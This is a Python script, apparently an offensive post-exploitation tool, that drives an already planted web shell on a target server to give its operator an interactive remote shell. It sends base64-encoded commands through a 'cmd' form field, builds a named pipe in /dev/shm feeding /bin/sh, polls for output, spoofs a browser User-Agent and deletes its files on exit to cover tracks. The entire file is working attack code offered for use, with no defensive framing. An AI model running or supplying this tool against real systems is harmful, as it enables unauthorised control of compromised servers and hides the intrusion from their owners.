#!/usr/bin/python3

import requests
import time
import threading
import sys
import signal
import argparse
from base64 import b64encode
from random import randrange

class WebShellC2:
    def __init__(self, url, interval=1.5):
        self.url = url
        self.interval = interval
        self.session_id = randrange(1000, 9999)
        self.stdin = f"/dev/shm/input.{self.session_id}"
        self.stdout = f"/dev/shm/output.{self.session_id}"
        self.is_running = True
        
        self.headers = {
            'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/91.0.4472.124 Safari/537.36'
        }

    def _send_payload(self, raw_cmd):
        cmd_b64 = b64encode(raw_cmd.encode('utf-8')).decode('utf-8')
        data = {
            'cmd': f'echo "{cmd_b64}" | base64 -d | sh'
        }

        try:
            response = requests.post(self.url, data=data, headers=self.headers, timeout=5)
            return response.text.strip()
        except requests.exceptions.RequestException:
            return None

    def setup_environment(self):
        print("[*] Setting up pipes at /dev/shm...")
        setup_cmd = f"mkfifo {self.stdin}; tail -f {self.stdin} | /bin/sh 2>&1 > {self.stdout}"
        self._send_payload(setup_cmd)

    def write_command(self, cmd):
        cmd_b64 = b64encode(cmd.encode('utf-8')).decode('utf-8')
        wrapper = f'echo "{cmd_b64}" | base64 -d >> {self.stdin}'
        self._send_payload(wrapper)

    def read_output_loop(self):
        read_cmd = f"/bin/cat {self.stdout}"
        clear_cmd = f"echo -n '' > {self.stdout}"

        while self.is_running:
            output = self._send_payload(read_cmd)
            if output:
                print(f"\r{output}")
                print("> ", end="", flush=True)
                self._send_payload(clear_cmd)
            
            time.sleep(self.interval)

    def cleanup(self):
        self.is_running = False
        print("\n[!] Cleaning up tracks...")
        self._send_payload(f"/bin/rm {self.stdin} {self.stdout}")
        print("[*] Session closed.")
        sys.exit(0)

def main():
    parser = argparse.ArgumentParser(description='Async Web Shell C2 Client')
    parser.add_argument('-u', '--url', required=True, help='Target URL')
    args = parser.parse_args()

    client = WebShellC2(args.url)

    def signal_handler(sig, frame):
        client.cleanup()
    signal.signal(signal.SIGINT, signal_handler)

    client.setup_environment()

    reader_thread = threading.Thread(target=client.read_output_loop)
    reader_thread.daemon = True
    reader_thread.start()

    time.sleep(1)
    print("[*] Interactive Shell Ready.")

    while True:
        try:
            cmd = input("> ")
            if cmd.strip() == 'exit':
                client.cleanup()
            if cmd.strip():
                client.write_command(cmd)
                time.sleep(0.5)
        except EOFError:
            client.cleanup()

if __name__ == "__main__":
    main()
